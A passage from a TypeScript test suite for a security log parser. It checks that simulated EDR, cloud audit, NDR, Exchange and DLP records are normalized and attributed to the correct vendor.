      Tactic: "Credential Access", Technique: "OS Credential Dumping" } });
  if (!cs) bad.push("crowdstrike: not claimed");
  else {
    if (!cs.action) bad.push("crowdstrike: no action — a prevention is indistinguishable from a detect-only alert");
    if (!/Prevention, process killed/.test(String(cs.fields?.disposition)))
      bad.push(`crowdstrike: the prevention verdict is dropped (${cs.fields?.disposition})`);
    if (cs.fields?.mitreTactic !== "Credential Access" || !cs.fields?.mitreTechnique)
      bad.push("crowdstrike: the ATT&CK mapping CrowdStrike already assigned is discarded");
    // A name must never be filed where a rule expects an ID.
    if (cs.fields?.mitreTechniqueId === "OS Credential Dumping")
      bad.push("crowdstrike: a technique NAME was stored in the technique ID field");
  }

  const bt = P({ timestamp: "2026-08-03T12:00:00.000Z", policy_name: "Block Admin Tools",
    status: "Denied", user: "CORP\\mallory", application: "mimikatz.exe", source_ip: "198.51.100.77" });
  const btOk = P({ timestamp: "2026-08-03T12:01:00.000Z", policy_name: "Allow Dev Tools",
    status: "Elevated", user: "CORP\\jsmith", application: "code.exe", source_ip: "10.0.0.5" });
  if (!bt || !btOk) bad.push("beyondtrust: not claimed");
  else {
    if (bt.level === "info") bad.push("beyondtrust: a blocked privileged launch is level info — below every threshold");
    if (!bt.action) bad.push("beyondtrust: a denied elevation has no action field");
    if (bt.action === btOk.action) bad.push("beyondtrust: a denial and an elevation carry the same action");
  }
  // A record with no user must not be attributed to a synthetic "unknown" entity.
  const btNoUser = P({ policy_name: "P", status: "Denied", application: "x.exe", source_ip: "10.0.0.9" });
  if (btNoUser && btNoUser.user === "unknown")
    bad.push("beyondtrust: a record with no user is attributed to the literal principal 'unknown'");

  ok(bad.length === 0,
    `EDR events keep the command line, the device and the verdict${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ defender / carbonblack / cortex / mde-alerts / crowdstrike / beyondtrust all complete");
}

// ── 2w. Cloud audit and NDR: the object, the caller and the destination ─────
{
  console.log("\n=== cloud/NDR: which bucket, which caller, which destination ===");
  // Six sources whose most important field was in the record and in no
  // normalized field. Elasticsearch's audit log is written ONLY in flat dotted
  // keys, and the parser admitted the doc on one (`node.name`) then read NESTED
  // paths, so every record normalized to the message "  " — while parserUsed
  // stayed "elasticsearch", so parser-health counted them as parsed. A bare
  // `eventId` was enough for the Tracee parser to claim any JSON, which
  // destroyed the whole Oracle OCI stream at parse time and poisoned the Tracee
  // source with blanks. Alibaba ActionTrail lands in parseCloudTrail but spells
  // the caller IP `sourceIpAddress` (lowercase p). CloudTrail S3 data events —
  // the primary telemetry for cloud data exfiltration — named neither bucket nor
  // object key. Vectra exposes destinations only under grouped_details[]. And
  // Proofpoint's SIEM API envelope always sends all four collection keys, so
  // `messagesDelivered ?? messagesBlocked` resolved to an EMPTY array and the
  // whole response fell through to the generic JSON parser.
  const bad: string[] = [];
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };

  const esDeny = P({ "@timestamp": "2026-08-03T10:00:00.000Z", "node.name": "es-node-1",
    "event.type": "transport", "event.action": "access_denied", "user.name": "svc_reporting",
    "user.realm": "native", "origin.address": "203.0.113.9:44122", "origin.type": "rest",
    action: "indices:data/read/search", indices: ["pii-customers-2026"] });
  const esOk = P({ "@timestamp": "2026-08-03T10:00:01.000Z", "node.name": "es-node-1",
    "event.type": "transport", "event.action": "access_granted", "user.name": "svc_reporting",
    "origin.address": "203.0.113.9:44122", action: "indices:data/read/search",
    indices: ["pii-customers-2026"] });
  if (!esDeny || !esOk) bad.push("elasticsearch: not claimed");
  else {
    if (esDeny.user !== "svc_reporting") bad.push(`elasticsearch: flat dotted user.name not read (${esDeny.user})`);
    if (esDeny.sourceIp !== "203.0.113.9") bad.push(`elasticsearch: origin.address not read as an IP (${esDeny.sourceIp})`);
    if (esDeny.action === esOk.action) bad.push("elasticsearch: access_denied is indistinguishable from access_granted");
    if (esDeny.level === esOk.level) bad.push("elasticsearch: a denial is stamped at the same level as a grant");
    if (!/pii-customers-2026/.test(String(esDeny.message))) bad.push("elasticsearch: the index that was reached for is dropped");
  }

  const oci = P({ eventType: "com.oraclecloud.objectstorage.deletebucket", cloudEventsVersion: "0.1",
    source: "ObjectStorage", eventTime: "2026-08-03T10:00:00Z", eventId: "e1",
    data: { compartmentName: "prod", eventName: "DeleteBucket",
      identity: { principalName: "mallory", principalId: "ocid1.user.oc1..b", ipAddress: "203.0.113.77" },
      request: { id: "req1", path: "/n/ns/b/audit-archive", action: "DELETE" },
      response: { status: "401", message: "NotAuthenticated" } } });
  if (!oci) bad.push("oci: not claimed");
  else {
    if (String(oci.parserUsed) === "parseTraceeB167Json")
      bad.push("oci: a bare eventId lets the Tracee parser claim the whole OCI stream and emit it empty");
    if (!oci.user || !oci.sourceIp) bad.push(`oci: principal or caller IP lost (user=${oci.user}, ip=${oci.sourceIp})`);
  }
  // A genuine Tracee record must still reach its own parser.
  const tracee = P({ timestamp: 1754216400000000000, processId: 4242, hostName: "node-1",
    processName: "curl", containerId: "c1", eventId: "257", eventName: "security_file_open", argsNum: 4 });
  if (!tracee || !/tracee/i.test(String(tracee.parserUsed)))
    bad.push(`tracee: a real Tracee event no longer reaches its parser (${tracee?.parserUsed})`);

  const ali = P({ eventId: "a1", eventName: "CreateAccessKey", eventSource: "ram.aliyuncs.com",
    eventTime: "2026-08-03T10:00:00Z", eventType: "ApiCall", sourceIpAddress: "203.0.113.55",
    userIdentity: { accountId: "123", type: "ram-user", userName: "mallory" }, acsRegion: "cn-hangzhou" });
  if (!ali) bad.push("alibaba: not claimed");
  else if (ali.sourceIp !== "203.0.113.55")
    bad.push(`alibaba: the caller IP is dropped on the field-name casing (${ali.sourceIp}) — no geo, no intel, no pivot`);

  const s3 = P({ eventVersion: "1.09",
    userIdentity: { type: "IAMUser", arn: "arn:aws:iam::111:user/mallory", accountId: "111", userName: "mallory" },
    eventTime: "2026-08-03T10:00:00Z", eventSource: "s3.amazonaws.com", eventName: "GetObject",
    awsRegion: "us-east-1", sourceIPAddress: "203.0.113.44",
    requestParameters: { bucketName: "acme-pii-exports", key: "2026/customers.csv.gz" },
    readOnly: true, eventType: "AwsApiCall", managementEvent: false, recipientAccountId: "111" });
  if (!s3) bad.push("cloudtrail s3: not claimed");
  else {
    if (!/acme-pii-exports/.test(String(s3.message)))
      bad.push("cloudtrail s3: the bucket is absent — no hunt can scope to a sensitive bucket");
    if (!/customers\.csv\.gz/.test(String(s3.message)))
      bad.push("cloudtrail s3: the object key is absent — an analyst cannot see what was reached for");
  }

  const vec = P({ id: 9001, detection_type: "Hidden HTTPS Tunnel", category: "COMMAND & CONTROL",
    threat: 85, certainty: 90, src_ip: "10.4.2.15", src_host: { name: "wks-042" }, state: "active",
    grouped_details: [{ dst_ips: ["45.77.12.9"], dst_ports: [443], bytes_sent: 1048576, bytes_received: 2048 }] });
  if (!vec) bad.push("vectra: not claimed");
  else {
    if (vec.destinationIp !== "45.77.12.9")
      bad.push(`vectra: grouped_details[].dst_ips never reaches destinationIp (${vec.destinationIp}) — the pivot IOC is lost`);
    if (vec.port !== 443) bad.push(`vectra: the destination port is dropped (${vec.port})`);
    if (!/bytes_sent=1048576/.test(String(vec.message))) bad.push("vectra: the exfiltration-volume signal is dropped");
  }

  const pp = P({ queryEndTime: "2026-08-03T10:00:00Z", messagesDelivered: [], clicksBlocked: [],
    messagesBlocked: [{ GUID: "g1", sender: "attacker@evil.test",
      recipient: ["jsmith@corp.com", "ahmed@corp.com"], subject: "Invoice overdue",
      senderIP: "203.0.113.66", messageTime: "2026-08-03T09:59:00Z",
      threatsInfoMap: [{ threatType: "attachment", classification: "malware", threat: "a".repeat(64),
        threatStatus: "active" }],
      messageParts: [{ filename: "inv.docm", sha256: "b".repeat(64) }] }] });
  if (!pp) bad.push("proofpoint: not claimed");
  else {
    if (String(pp.parserUsed) !== "proofpoint-tap-json")
      bad.push(`proofpoint: the SIEM API envelope falls through to ${pp.parserUsed} — every email field lost`);
    else {
      if (!/attacker@evil\.test/.test(String(pp.message))) bad.push("proofpoint: the sender is dropped");
      if (!/ahmed@corp\.com/.test(String(pp.message))) bad.push("proofpoint: the recipient list is truncated to one");
      if (pp.sourceIp !== "203.0.113.66") bad.push(`proofpoint: senderIP never reaches sourceIp (${pp.sourceIp})`);
      if (!(pp.iocs || []).some((i: string) => /^sha256:/.test(i))) bad.push("proofpoint: the attachment hash never becomes an IOC");
      if (!pp.action) bad.push("proofpoint: the envelope says the message was BLOCKED and that never reaches action");
    }
  }

  ok(bad.length === 0,
    `cloud audit and NDR events name the object, the caller and the destination${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ elasticsearch / oci / alibaba / cloudtrail-s3 / vectra / proofpoint all resolve");
}

// ── 2x. Exchange message tracking: who sent it, and to whom ────────────────
{
  console.log("\n=== Exchange MSGTRK: the sender is a person, not a Message-ID ===");
  // Two independent bugs on one log family. parseMessageTraceCSV's guard is an
  // '@', six commas and a Deliver/Fail-ish token, which swallows on-premises
  // MSGTRK rows whole — and its column heuristic takes the FIRST field
  // containing '@', which in MSGTRK is column 10, the RFC-5322 MESSAGE-ID. So
  // the user pivot was a Message-ID string and the real sender was never
  // stored. The rows that did reach parseExchange fared no better: its
  // recipient regex looked for an address inside CURLY BRACES, which Exchange
  // message tracking never emits, so every row read `to=?`; and its sender
  // regex took the first bare comma-delimited address, which on a
  // single-recipient RECEIVE row is the RECIPIENT. Any exfiltration or BEC rule
  // keyed on "internal user sent mail to an external domain" was blind in both
  // directions.
  const bad: string[] = [];
  const P = (l: string) => { try { return parseLogLine(l) as any; } catch { return null; } };
  const TAIL = ',,,,,,,15.01.0000.000';

  const deliver = P('2026-08-03T10:00:00.000Z,10.0.0.5,mbx01.contoso.com,10.0.0.9,mbx02.contoso.com,,'
    + 'Intra-Organization SMTP Send,STOREDRIVER,DELIVER,12345,<CY4PR12MB1234@namprd12.prod.outlook.com>,d1,'
    + '"partner@external-vendor.com;finance@contoso.com",,53211,2,,,"Q3 numbers attached",'
    + 'jsmith@contoso.com,jsmith@contoso.com,,Originating' + TAIL);
  const fail = P('2026-08-03T10:05:00.000Z,203.0.113.9,evil.zz,10.0.0.9,mbx02.contoso.com,,'
    + 'Inbound from Internet,SMTP,FAIL,12346,<9911@evil.zz>,d2,"jsmith@contoso.com",550 5.7.1,4211,1,,,'
    + '"Invoice overdue",attacker@evil.zz,attacker@evil.zz,,Incoming' + TAIL);
  const receive = P('2026-08-03T10:06:00.000Z,203.0.113.9,evil.zz,10.0.0.9,mbx02.contoso.com,,'
    + 'Inbound from Internet,SMTP,RECEIVE,12347,<9912@evil.zz>,d3,"jsmith@contoso.com",,4211,1,,,'
    + '"Payroll update",attacker@evil.zz,attacker@evil.zz,,Incoming' + TAIL);
  // This block asserts that the SENDER COLUMN is read correctly — the original
  // defect was a regex that grabbed the recipient off a RECEIVE row. It used
  // `user` as the proxy for that, which was fine while `user` was always the
  // sender. It no longer is: a tracking row is a message hop, so the party
  // inside the organisation is the sender outbound and the RECIPIENT inbound,
  // and on these very rows the old expectation demanded `attacker@evil.zz` be
  // the principal over `jsmith@contoso.com`, the mailbox that was written to.
  // The sender assertion moves to fields.senderAddress, which exists for
  // exactly this and is checked on every row; the Message-ID guard stays on
  // `user`, and the principal is now asserted per direction.
  for (const [n, r, sender, principal] of [["DELIVER", deliver, "jsmith@contoso.com", "jsmith@contoso.com"],
                                ["FAIL", fail, "attacker@evil.zz", "jsmith@contoso.com"],
                                ["RECEIVE", receive, "attacker@evil.zz", "jsmith@contoso.com"]] as [string, any, string, string][]) {
    if (!r) { bad.push(`msgtrk ${n}: not claimed`); continue; }
    if (String(r.parserUsed) !== "exchange")
      bad.push(`msgtrk ${n}: claimed by ${r.parserUsed}, which reads the wrong schema`);
    if (/^</.test(String(r.user ?? "")))
      bad.push(`msgtrk ${n}: the user pivot is a Message-ID, not a person (${r.user})`);
    if (r.fields?.senderAddress !== sender)
      bad.push(`msgtrk ${n}: sender column is ${r.fields?.senderAddress}, expected ${sender}`);
    if (r.user !== principal)
      bad.push(`msgtrk ${n}: the principal is ${r.user}, expected ${principal} ` +
               `(sender outbound, recipient inbound)`);
  }
  if (deliver) {
    // The multi-recipient column is quoted and semicolon-separated.
    if (!/partner@external-vendor\.com/.test(String(deliver.message)) ||
        !/finance@contoso\.com/.test(String(deliver.message)))
      bad.push("msgtrk DELIVER: the recipient list is not extracted — an exfil rule cannot see the external domain");
    if (deliver.fields?.recipientCount !== 2)
      bad.push(`msgtrk DELIVER: recipient count wrong (${deliver.fields?.recipientCount})`);
    if (!/Q3 numbers attached/.test(String(deliver.message))) bad.push("msgtrk DELIVER: the subject is dropped");
  }
  if (receive && /to=\?/.test(String(receive.message)))
    bad.push("msgtrk RECEIVE: the recipient regex still looks for curly braces Exchange never emits");
  if (fail && fail.level === "info") bad.push("msgtrk FAIL: a delivery failure is level info");

  // The cloud Exchange Online Message Trace CSV is a DIFFERENT schema and must
  // still reach its own parser.
  const trace = P('"contoso.onmicrosoft.com","<abc@contoso.com>","2026-08-03T10:00:00",'
    + '"jsmith@contoso.com","partner@external-vendor.com","Q3 numbers","Delivered","10.0.0.9","203.0.113.9","53211"');
  if (!trace || String(trace.parserUsed) !== "messagetrace-csv")
    bad.push(`message trace: the Exchange Online CSV no longer routes to messagetrace-csv (${trace?.parserUsed})`);

  ok(bad.length === 0,
    `Exchange message tracking names the sender and every recipient${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ msgtrk DELIVER/FAIL/RECEIVE keep sender + recipients; message-trace CSV unaffected");
}

// ── 2y. A gate keyed on a universal field name must not claim another vendor ─
{
  console.log("\n=== over-broad gates: policy_name / session_id / alert_id / rule ===");
  // A bare truthiness test on a universally-named field reduces a parser's gate
  // to "any JSON that happens to carry this key". Seventeen parsers did exactly
  // that, and the consequence is the worst failure mode in the file:
  // mis-attributed telemetry looks like trustworthy data about a product the
  // customer may not even run, while the event that actually happened goes
  // unrecorded as itself. Two were reachable and provably wrong — a Microsoft
  // Defender for Cloud Apps mass-download alert was labelled Trellix DLP on
  // {policy_name, severity}, and a real Trellix DLP incident was labelled
  // Symantec DLP on {policy_name, action} — and fifteen more were latent,
  // sitting behind the JSON short-circuit where nothing could reach them yet.
  const bad: string[] = [];
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };

  // Each vendor's own record must reach its own parser.
  const trellix = P({ event_type: "dlp_incident", policy_name: "PII Egress", rule_name: "SSN Pattern",
    severity: "high", source_user: "mallory@corp.com", file_name: "customers.xlsx",
    content_type: "application/vnd.ms-excel", classification: "Confidential", action: "Blocked",
    destination_type: "USB" });
  const symantec = P({ incident_id: "INC-4411", policy_name: "PII Egress", severity: "high",
    action: "Blocked", detection_server: "ds-01", data_owner: "finance", file_name: "customers.xlsx",
    timestamp: "2026-08-03T10:00:00Z" });
  if (!trellix || !/Trellix/i.test(String(trellix.parserUsed) + String(trellix.message)))
    bad.push(`trellix: a real Trellix DLP incident is claimed by ${trellix?.parserUsed}`);
  if (!symantec || !/symantec/i.test(String(symantec.parserUsed)))
    bad.push(`symantec: a real Symantec DLP incident is claimed by ${symantec?.parserUsed}`);
  if (trellix && symantec && String(trellix.parserUsed) === String(symantec.parserUsed))
    bad.push("dlp: two different vendors' incidents collapse onto one parser");

  // And another vendor's record must NOT be claimed by either.
  const mcas = P({ policy_name: "Mass download by a single user", app_id: "20892",
    appName: "Microsoft SharePoint Online", alertType: "ALERT_CABINET_EVENT_MATCH_AUDIT",
    timestamp: "2026-08-03T10:00:00Z", severity: "high", user: "mallory@contoso.com",
    src_ip: "203.0.113.9", message: "Mass download policy matched: 812 files" });
  if (mcas && /trellix|symantec/i.test(String(mcas.parserUsed)))
    bad.push(`mcas: a Defender for Cloud Apps alert is attributed to ${mcas.parserUsed}`);
  if (mcas && !/812 files/.test(String(mcas.message)))
    bad.push("mcas: the alert's own text is dropped by whatever claimed it");

  // The universal-key gates that were latent: a foreign record carrying only the
  // universal field must not be claimed.
  const foreign: [string, any][] = [
    ["sshd session_id", { session_id: "abcd-1234", event: "session.start", user: "jsmith",
      src_ip: "10.0.0.5", service: "sshd", host: "web01", outcome: "success" }],
    ["backup itemName", { itemName: "backup-2026-08-03", vendor: "Veeam", eventType: "BackupJobFinished",
      result: "Success", jobId: "j1" }],
    ["waf alert_id", { alert_id: "waf-1", severity: "high", message: "SQLi blocked",
      uri: "/login", src_ip: "203.0.113.9" }],
    ["generic rule", { rule: "detect-something", severity: "medium", message: "matched",
      timestamp: "2026-08-03T10:00:00Z" }],
    ["generic policy", { policy_name: "Corp Baseline", severity: "low",
      message: "policy applied", timestamp: "2026-08-03T10:00:00Z" }],
  ];
  const CLAIMERS = /centrify|akeyless|boundary|exabeam|falco|arbor|orca|digitalshadows|digital_shadows|cyberark|beyondtrust|ping|cloudapps|apigateway/i;
  for (const [n, o] of foreign) {
    const r = P(o);
    if (r && CLAIMERS.test(String(r.parserUsed)))
      bad.push(`${n}: claimed by ${r.parserUsed} on a universally-named field alone`);
  }

  ok(bad.length === 0,
    `a universal field name alone never attributes a record to a vendor${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ trellix / symantec / mcas each land correctly; 5 foreign shapes unclaimed");
}

// ── 2z. A claimed line may never be stored with an empty message ────────────
{
  console.log("\n=== no parser claims a line and emits nothing ===");
  // ~850 parsers shared the literal `obj.message || obj.msg || obj.description
  // || ""`. Almost no vendor JSON uses the word "message", so any record lacking
  // all three was claimed and emitted BLANK. That is strictly worse than
  // declining the line: the row is marked parsed so nothing retries it, yet it is
  // unreadable in search, unmatched by every message-substring rule, and
  // invisible to the post-parse IOC sweep — which scans `message` and finds
  // nothing to scan, so hashes, URLs and CVEs in the record never surface. It was
  // found and fixed three separate times as a one-off (netflow-b169,
  // tracee-b167, veeam-ext) before being addressed as the class it is.
  const bad: string[] = [];
  let checked = 0;
  for (const e of corpus) {
    let r: any; try { r = parseLogLine(e.line); } catch { continue; }
    if (!r || String(r.parserUsed) === "raw") continue;
    checked++;
    if (!String(r.message ?? "").trim()) bad.push(`${r.parserUsed} <- ${e.label ?? e.line.slice(0, 40)}`);
  }
  ok(bad.length === 0,
    `all ${checked} claimed corpus lines carry a non-empty message${bad.length ? ` — ${bad.length} blank: ` + bad.slice(0, 8).join("; ") : ""}`);
  if (bad.length === 0) console.log(`  ✓ ${checked} claimed lines, 0 blank messages`);

  // And the shape that caused it: a record with none of message/msg/description
  // must still summarise itself rather than come out empty.
  const nomsg: string[] = [];
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };
  const SHAPES: [string, any][] = [
    ["tracee",  { timestamp: 1754216400000000000, processId: 4242, hostName: "node-1", processName: "curl",
                  containerId: "c1", eventId: "257", eventName: "security_file_open", argsNum: 4 }],
    ["veeam",   { itemName: "backup-2026-08-03", vendor: "Veeam", eventType: "BackupJobFinished",
                  result: "Success", jobId: "j1" }],
    ["netflow", { source: "netflow", netflow: { version: 9, ipv4_src_addr: "10.4.2.15",
                  ipv4_dst_addr: "203.0.113.77", l4_dst_port: 445 } }],
    ["bare",    { source: "netflow", netflow: "v1", flow_records: "v1" }],
  ];
  for (const [n, o] of SHAPES) {
    const r = P(o);
    if (r && String(r.parserUsed) !== "raw" && !String(r.message ?? "").trim())
      nomsg.push(`${n} -> ${r.parserUsed} emitted a blank message`);
  }
  // Fixing ~850 parsers at source replaced ONE exact expression; variants like
  // `obj.message || obj.msg || obj.description || obj.alert_type || ""` survived
  // and four surfaced the moment realistic records were written for parsers the
  // corpus never exercised. Chasing expressions cannot close a class, so a
  // post-parse backstop does — assert it holds against shapes designed to defeat
  // every message expression in the file.
  const HOSTILE = ['{"a":1}', '{"severity":"high"}', '{"policy":"x","kind":"Pod"}',
    '{"eventName":"y","processId":1}', '{"alert_type":"z"}', '{"rule_name":"r"}',
    '{"finding":"f"}', '{"image":"i"}', '[]', '{}'];
  const blank: string[] = [];
  for (const l of HOSTILE) {
    let r: any; try { r = parseLogLine(l); } catch { continue; }
    if (r && String(r.parserUsed) !== "raw" && !String(r.message ?? "").trim())
      blank.push(`${r.parserUsed} <- ${l}`);
  }
  ok(blank.length === 0,
    `no message expression in the file can produce a blank claimed row${blank.length ? " — " + blank.join("; ") : ""}`);

  ok(nomsg.length === 0,
    `a record with no message/msg/description key summarises itself${nomsg.length ? " — " + nomsg.join("; ") : ""}`);
  if (nomsg.length === 0) console.log("  ✓ records lacking the conventional message keys render their own fields");
}

// ── 3a. A text parser must never claim a JSON document ─────────────────────
{
  console.log("\n=== text parsers decline JSON documents ===");
  // A text/syslog parser's gate is usually a vendor-name substring, which the
  // vendor's own JSON satisfies just as well as its syslog. The moment a
  // `{`-leading line reaches the text chain, those parsers claim it AHEAD of the
  // *Json parser written for it: parseAkeylessVaultSyslog and
  // parseDigitalShadowsSyslog were each observed intercepting their own vendor's
  // JSON record and emitting the raw blob as the message. parseJSON currently
  // short-circuits `{`-leading lines at dispatch step 1, so this is
  // defence-in-depth today — and the prerequisite for lifting that
  // short-circuit, which is what makes 800 shadowed parsers reachable.
  const bad: string[] = [];

  // Every parser that takes a raw line and does not itself parse JSON must
  // decline a JSON document. Verified structurally: the guard is present in each.
  // Bound each body at the next function of ANY signature, not the next
  // `(line: string)` one. Slicing only between text parsers swept up every
  // obj-taking parser that happened to sit between two of them, so a
  // `JSON.parse` added to an unrelated (obj: any) parser was attributed to
  // whichever text parser preceded it — reporting a live parser as dead code.
  // Scanned PER FILE so a body can never leak across a pack-file boundary and
  // swallow the next file's imports (which name _parseJsonMemo / _isJsonDoc).
  const anyFnRe = /^(?:export )?function (parse\w+)\((line|obj): [\w ]+\): NormalizedLog \| null \{$/gm;
  // A body ends at the next TOP-LEVEL FUNCTION OF ANY KIND, not at the next
  // parser. Bounding it at the next parser was the surviving half of a defect
  // this file already fixed once: a HELPER declared between two parsers — say
  // an `_azureArmFacts(obj: any): string` sitting after a text parser — is not
  // a parser, so it was swallowed into the preceding parser's body. Its
  // `JSON.parse` then read as that parser decoding the line it had just
  // declined, and the sweep reported a healthy parser as dead code. The failure
  // direction is what makes it worth bounding tightly: it points at a parser
  // that is fine, and the obvious way to make the gate green is to change that
  // parser.
  const anyTopLevelFnRe = /^(?:export )?(?:async )?function \w+\(/gm;
  const bodies: [string, string][] = [];
  for (const lpSrc of srcFiles) {
    const all: [number, string, string][] = [];
    let fm: RegExpExecArray | null;
    anyFnRe.lastIndex = 0;
    while ((fm = anyFnRe.exec(lpSrc)) !== null) all.push([fm.index, fm[1], fm[2]]);
    const fnStarts: number[] = [];
    anyTopLevelFnRe.lastIndex = 0;
    while ((fm = anyTopLevelFnRe.exec(lpSrc)) !== null) fnStarts.push(fm.index);
    for (let i = 0; i < all.length; i++) {
      if (all[i][2] !== "line") continue;                  // text parsers only
      const nextParser = i + 1 < all.length ? all[i + 1][0] : lpSrc.length;
      const nextAnyFn = fnStarts.find((x) => x > all[i][0]) ?? lpSrc.length;
      bodies.push([all[i][1], lpSrc.slice(all[i][0], Math.min(nextParser, nextAnyFn))]);
    }
  }
  let textParsers = 0, guarded = 0;
  for (const [name, body] of bodies) {
    if (body.includes("_parseJsonMemo") || body.includes("JSON.parse")) continue;
    textParsers++;
    if (body.includes("_isJsonDoc(line)")) guarded++;
    else bad.push(name);
  }
  // The INVERSE hazard, which is silent: a parser that both declines JSON
  // documents AND parses JSON internally is dead code for its only input shape.
  // The 1,936-parser codemod that added the guard excluded JSON parsers by
  // inspecting each body; this asserts it stayed excluded, in both directions.
  //
  // The hazard is decoding THE LINE after declining it — not decoding JSON at
  // all. Vendors embed JSON blobs inside key=value syslog records all the time
  // (OpenCanary's `logdata={"USERNAME":…}` is one, and it carries the account
  // an attacker tried against the decoy), and a parser reading a captured blob
  // is perfectly reachable. Flagging any `JSON.parse` in a guarded text parser
  // made the honest fix for that dropped field indistinguishable from dead
  // code, so this looks at WHAT is being decoded: the raw line, or a capture
  // taken from it.
  const decodesTheLine = /(?:JSON\.parse|_parseJsonMemo)\(\s*(?:line|trimmed|raw)\s*[,)]/;
  const selfDisabled: string[] = [];
  for (const [name, body] of bodies) {
    if (body.includes("_isJsonDoc(line)") && decodesTheLine.test(body)) selfDisabled.push(name);
  }
  ok(selfDisabled.length === 0,
    `no parser both declines a JSON document and then decodes that same line${selfDisabled.length ? " — dead: " + selfDisabled.slice(0, 6).join(", ") : ""}`);

  ok(bad.length === 0,
    `all ${textParsers} raw-line text parsers decline a JSON document${bad.length ? ` — ${bad.length} unguarded: ` + bad.slice(0, 6).join(", ") : ""}`);
  if (bad.length === 0) console.log(`  ✓ ${guarded}/${textParsers} text parsers guarded`);

  // `[` must NOT be treated as a JSON marker: bracketed-timestamp text logs are
  // common, and guarding on it sent ten corpus lines to the raw fallback.
  const P = (l: string) => { try { return parseLogLine(l) as any; } catch { return null; } };
  const BRACKETED: [string, string][] = [
    ["apache error", "[Wed Aug 03 10:00:00.123456 2026] [core:error] [pid 4242] [client 203.0.113.9:51515] AH00124: Request exceeded the limit of 10 internal redirects"],
    ["elasticsearch", "[2026-08-03T10:00:00,123][WARN ][o.e.c.r.a.DiskThresholdMonitor] [es-node-1] high disk watermark exceeded"],
    ["envoy access", '[2026-08-03T10:00:00.000Z] "GET /api/v1/login HTTP/1.1" 403 - 0 58 1 - "203.0.113.9" "sqlmap/1.7" "abc" "api.corp.com" "10.0.0.5:8080"'],
  ];
  const stillRaw: string[] = [];
  for (const [n, l] of BRACKETED) {
    const r = P(l);
    if (!r || String(r.parserUsed) === "raw") stillRaw.push(n);
  }
  ok(stillRaw.length === 0,
    `bracketed-timestamp text logs are not mistaken for JSON${stillRaw.length ? " — " + stillRaw.join(", ") + " fell to raw" : ""}`);
  if (stillRaw.length === 0) console.log("  ✓ apache-error / elasticsearch / envoy bracketed logs still parse");
}

// ── 3b. Vendor attribution: no gate rests on a key half the file also reads ──
{
  console.log("\n=== gate distinctiveness: the ratchet on over-broad attribution ===");
  // The measure that finally worked. Two hand-built detectors failed first: a
  // curated "universal field names" word list (missed risk_score, and every word
  // it missed was a live bug), then a name-token-overlap heuristic (293
  // candidates, mostly false — aws_kms_audit_event and webaclId ARE distinctive
  // but share no token with the parser's name). What works is asking the file
  // itself: count how many DIFFERENT parsers read a key. A key only its own
  // parser reads is distinctive; a key 30 parsers read is not, and gating on it
  // alone means "claim any JSON that carries it".
  //
  // This found two LIVE mis-attributions that every previous sweep missed: a
  // Zeek conn record claimed by parseSuricataEVE on {event_type, proto} and
  // emitted as "connection: undefined → undefined", and a Tenable vulnerability
  // finding claimed by parseGitLabSecurityJson on a bare string `scanner`.
  const srcLines = src.split("\n");
  const fnAt: (string | null)[] = [];
  {
    let cur: string | null = null;
    for (const l of srcLines) {
      const m = /^(?:export )?function (\w+)\(/.exec(l);
      if (m) cur = m[1]; else if (l === "}") cur = null;
      fnAt.push(cur);
    }
  }
  const keyFns = new Map<string, Set<string>>();
  for (let i = 0; i < srcLines.length; i++) {
    const fn = fnAt[i]; if (!fn) continue;
    for (const m of srcLines[i].matchAll(/obj\??\.(\w+)|obj\??\["(\w+)"\]/g)) {
      const k = (m[1] ?? m[2])!;
      if (!keyFns.has(k)) keyFns.set(k, new Set());
      keyFns.get(k)!.add(fn);
    }
  }
  // A parser's guards are a CONJUNCTION — every `return null` must be passed —
  // so the parser is only over-broad when NO single guard is a distinctive
  // requirement. A guard is distinctive when every one of its OR'd alternatives
  // is: a comparison to a literal, a regex/membership test, or a truthiness test
  // on a key few other parsers read. (Reading only the first guard over-reports
  // badly: it flagged GuardDuty and Mandiant, whose own markers — schemaVersion,
  // detectorId, mandiant_id, threat_rating — are each read by exactly 1 parser.)
  const THRESHOLD = 20;
  const offenders: string[] = [];
  const fnStarts: [number, string][] = [];
  for (let i = 0; i < srcLines.length; i++) {
    const m = /^(?:export )?function (parse\w+)\(/.exec(srcLines[i]);
    if (m) fnStarts.push([i, m[1]]);
  }
  const GUARD = /if \(([\s\S]*?)\)\s*(?:\{\s*\n\s*return null;|return null;)/g;
  for (let i = 0; i < fnStarts.length; i++) {
    const [start, name] = fnStarts[i];
    const end = Math.min(i + 1 < fnStarts.length ? fnStarts[i + 1][0] : srcLines.length, fileEndOfLine(start));
    const body = srcLines.slice(start, end).join("\n");
    GUARD.lastIndex = 0;
    const guards: string[] = [];
    let gm: RegExpExecArray | null;
    while ((gm = GUARD.exec(body)) !== null) guards.push(gm[1]);
    if (!guards.length) continue;
    let anyDistinctive = false;
    const generic: string[] = [];
    for (const g of guards) {
      const alts = g.split("&&").map((x) => x.trim());
      let allDistinctive = true;
      for (const a of alts) {
        if (/[!=]==?\s*["']|\.test\(|includes\(|\.has\(|typeof /.test(a)) continue;
        const km = /^!\s*obj\??[.[]"?(\w+)"?\]?\s*$/.exec(a);
        if (!km) continue;
        const n = keyFns.get(km[1])?.size ?? 0;
        if (n >= THRESHOLD) { allDistinctive = false; generic.push(`${km[1]}(${n})`); break; }
      }
      if (alts.length && allDistinctive) { anyDistinctive = true; break; }
    }
    if (!anyDistinctive) offenders.push(`${name} — every guard satisfiable by ${generic.join(",")}`);
  }
  ok(offenders.length === 0,
    `no parser attributes a vendor when every one of its guards can be satisfied by keys ${THRESHOLD}+ other parsers read`
    + (offenders.length ? ` — ${offenders.length}: ` + offenders.slice(0, 6).join("; ") : ""));
  if (offenders.length === 0) console.log(`  ✓ every parser has at least one distinctive guard`);

  // And the two live cases, asserted behaviourally in both directions.
  const bad: string[] = [];
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };
